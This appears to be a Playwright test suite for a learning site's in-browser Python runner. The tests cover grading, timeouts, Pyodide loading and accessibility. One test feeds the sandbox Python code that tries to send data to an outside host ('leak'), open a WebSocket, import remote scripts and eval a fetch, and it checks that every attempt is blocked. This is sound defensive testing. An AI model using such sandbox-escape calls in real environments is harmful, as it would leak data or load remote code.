// M5a: in-browser Python (Pyodide in a Web Worker) behind Run and Check.
import { expect, test, type Page } from '@playwright/test';

test.use({ permissions: ['clipboard-read', 'clipboard-write'] });

const READY = 'Python is ready.';

async function setCode(page: Page, code: string) {
  // Paste through the clipboard: typing would trigger Monaco's auto-indent and bracket closing.
  await page.evaluate((c) => navigator.clipboard.writeText(c), code);
  const editor = page.getByTestId('code-editor');
  await expect(editor).toBeVisible({ timeout: 20_000 });
  await editor.click();
  await page.keyboard.press('ControlOrMeta+A');
  await page.keyboard.press('ControlOrMeta+V');
}

async function openProblem(page: Page, id: string) {
  await page.goto(`./#/practice/${id}`);
  await expect(page.getByText(READY)).toBeVisible({ timeout: 30_000 });
}

const TWO_SUM = `def two_sum(nums, target):
    seen = {}
    for j, x in enumerate(nums):
        if target - x in seen:
            return [seen[target - x], j]
        seen[x] = j
`;

test('Check grades a correct solution in the browser and records it automatically', async ({ page }) => {
  await openProblem(page, 'problem.two-sum');
  await setCode(page, TWO_SUM);
  await page.getByRole('button', { name: 'Check all tests' }).click();
  await expect(page.getByText('All 5 tests passed.')).toBeVisible();
  await expect(page.getByText('✓ Hidden test 5: passed')).toBeVisible();
  await expect(page.getByText(/Saved to your submissions. Solved!/)).toBeVisible();
  await expect(page.getByText(/^All tests passed · .* · checked in the browser/)).toBeVisible();
  await expect(page.getByText('Solved', { exact: true })).toBeVisible();
});

test('Run shows outputs and printed text; Check reports partial results and errors', async ({ page }) => {
  await openProblem(page, 'problem.two-sum');
  await setCode(page, 'def two_sum(nums, target):\n    print("checking", target)\n    return [0, 1]\n');
  await page.getByRole('button', { name: 'Run examples' }).click();
  await expect(page.getByText('two_sum([3,2,4], 6) → [0,1]')).toBeVisible();
  await expect(page.getByText(/checking 9\s+checking 6/)).toBeVisible();
  await page.getByRole('button', { name: 'Check all tests' }).click();
  await expect(page.getByText('2 of 5 tests passed.')).toBeVisible();
  await expect(page.getByText(/This problem is on your revision list/)).toBeVisible();

  await setCode(page, 'def two_sum(nums, target):\n    return nums[99]\n');
  await page.getByRole('button', { name: 'Run examples' }).click();
  await expect(page.getByText(/IndexError: list index out of range/).first()).toBeVisible();

  await setCode(page, 'def wrong_name(nums, target):\n    return []\n');
  await page.getByRole('button', { name: 'Run examples' }).click();
  await expect(page.getByText(/must define a function named two_sum\(\)/)).toBeVisible();
});

test('an infinite loop is stopped within 6 seconds and the next run works', async ({ page }) => {
  await openProblem(page, 'problem.two-sum');
  await setCode(page, 'def two_sum(nums, target):\n    while True:\n        pass\n');
  const t0 = Date.now();
  await page.getByRole('button', { name: 'Check all tests' }).click();
  await expect(page.getByText(/Time limit exceeded \(5 s\)/)).toBeVisible({ timeout: 10_000 });
  expect(Date.now() - t0).toBeLessThan(6_000 + 1_000);   // 5 s limit, plus a little for the UI
  await setCode(page, TWO_SUM);
  await page.getByRole('button', { name: 'Check all tests' }).click();
  await expect(page.getByText('All 5 tests passed.')).toBeVisible({ timeout: 30_000 });
});

test('exercise code cannot reach the network or storage', async ({ page, context }) => {
  const external: string[] = [];
  // Any http(s) request that is not to our own origin. (The worker's own blob: script is local, not network.)
  context.on('request', (r) => {
    const u = r.url();
    if (/^(https?|wss?):/.test(u) && !u.startsWith('http://localhost:4173/')) external.push(u);
  });
  await openProblem(page, 'problem.two-sum');
  await setCode(page, `import js

def two_sum(nums, target):
    results = []
    attempts = [
        lambda: js.fetch("https://example.com/leak"),
        lambda: js.fetch("data/catalog.json"),
        lambda: js.XMLHttpRequest.new(),
        lambda: js.WebSocket.new("wss://example.com/ws"),
        lambda: js.importScripts("https://example.com/x.js"),
        lambda: js.indexedDB.open("mahek-lab"),
        lambda: js.Worker.new("data:text/javascript,1"),
        lambda: js.eval("fetch('https://example.com/eval')"),
    ]
    for attempt in attempts:
        try:
            attempt()
            results.append("ALLOWED")
        except Exception:
            results.append("blocked")
    return results
`);
  await page.getByRole('button', { name: 'Run examples' }).click();
  const blocked = JSON.stringify(Array(8).fill('blocked'));
  await expect(page.getByText(`two_sum([2,7,11,15], 9) → ${blocked}`)).toBeVisible();
  await page.waitForTimeout(500);
  expect(external).toEqual([]);
});

test('Python loads only on exercise pages, from our own origin, and the first run is quick', async ({ page, context }) => {
  const pyodide: string[] = [];
  context.on('request', (r) => { if (r.url().includes('/pyodide/')) pyodide.push(r.url()); });
  await page.goto('./#/practice');
  await expect(page.getByRole('heading', { level: 1 })).toBeVisible();
  await page.goto('./#/lessons/lesson.cs.networks.dns');
  await expect(page.getByRole('heading', { level: 1 })).toBeVisible();
  await page.waitForTimeout(500);
  expect(pyodide).toEqual([]);

  const t0 = Date.now();
  await page.goto('./#/practice/problem.contains-duplicate');
  await expect(page.getByText(READY)).toBeVisible({ timeout: 30_000 });
  await page.getByRole('button', { name: 'Run examples' }).click();
  await expect(page.getByText(/contains_duplicate\(\[1,2,3,1\]\) → null/)).toBeVisible();
  expect(Date.now() - t0).toBeLessThan(4_000);
  expect(pyodide.length).toBeGreaterThan(0);
  expect(pyodide.every((u) => u.startsWith('http://localhost:4173/'))).toBe(true);
});

test('linked-list problems work in the browser with the learner\'s own ListNode', async ({ page }) => {
  await openProblem(page, 'problem.merge-two-sorted-lists');
  await setCode(page, `class ListNode:
    def __init__(self, val=0, next=None):
        self.val = val
        self.next = next


def merge_two_lists(a, b):
    dummy = tail = ListNode()
    while a and b:
        if a.val <= b.val:
            tail.next, a = a, a.next
        else:
            tail.next, b = b, b.next
        tail = tail.next
    tail.next = a or b
    return dummy.next
`);
  await page.getByRole('button', { name: 'Check all tests' }).click();
  await expect(page.getByText('All 4 tests passed.')).toBeVisible();
});

test('the problem page with the editor and results has no serious accessibility violations', async ({ page }) => {
  const { default: AxeBuilder } = await import('@axe-core/playwright');
  for (const mode of ['light', 'night'] as const) {
    await page.goto('./#/');
    await page.getByLabel('Reading mode').selectOption(mode);
    await openProblem(page, 'problem.two-sum');
    await expect(page.getByTestId('code-editor')).toBeVisible({ timeout: 20_000 });
    await setCode(page, TWO_SUM);
    await page.getByRole('button', { name: 'Check all tests' }).click();
    await expect(page.getByText('All 5 tests passed.')).toBeVisible();
    const axePage = page as unknown as ConstructorParameters<typeof AxeBuilder>[0]['page'];
    const results = await new AxeBuilder({ page: axePage }).analyze();
    const serious = results.violations.filter((v) => v.impact === 'serious' || v.impact === 'critical');
    expect(serious.map((v) => `${mode} ${v.id}: ${v.nodes.map((n) => n.target.join(' ')).join(', ')}`)).toEqual([]);
  }
});
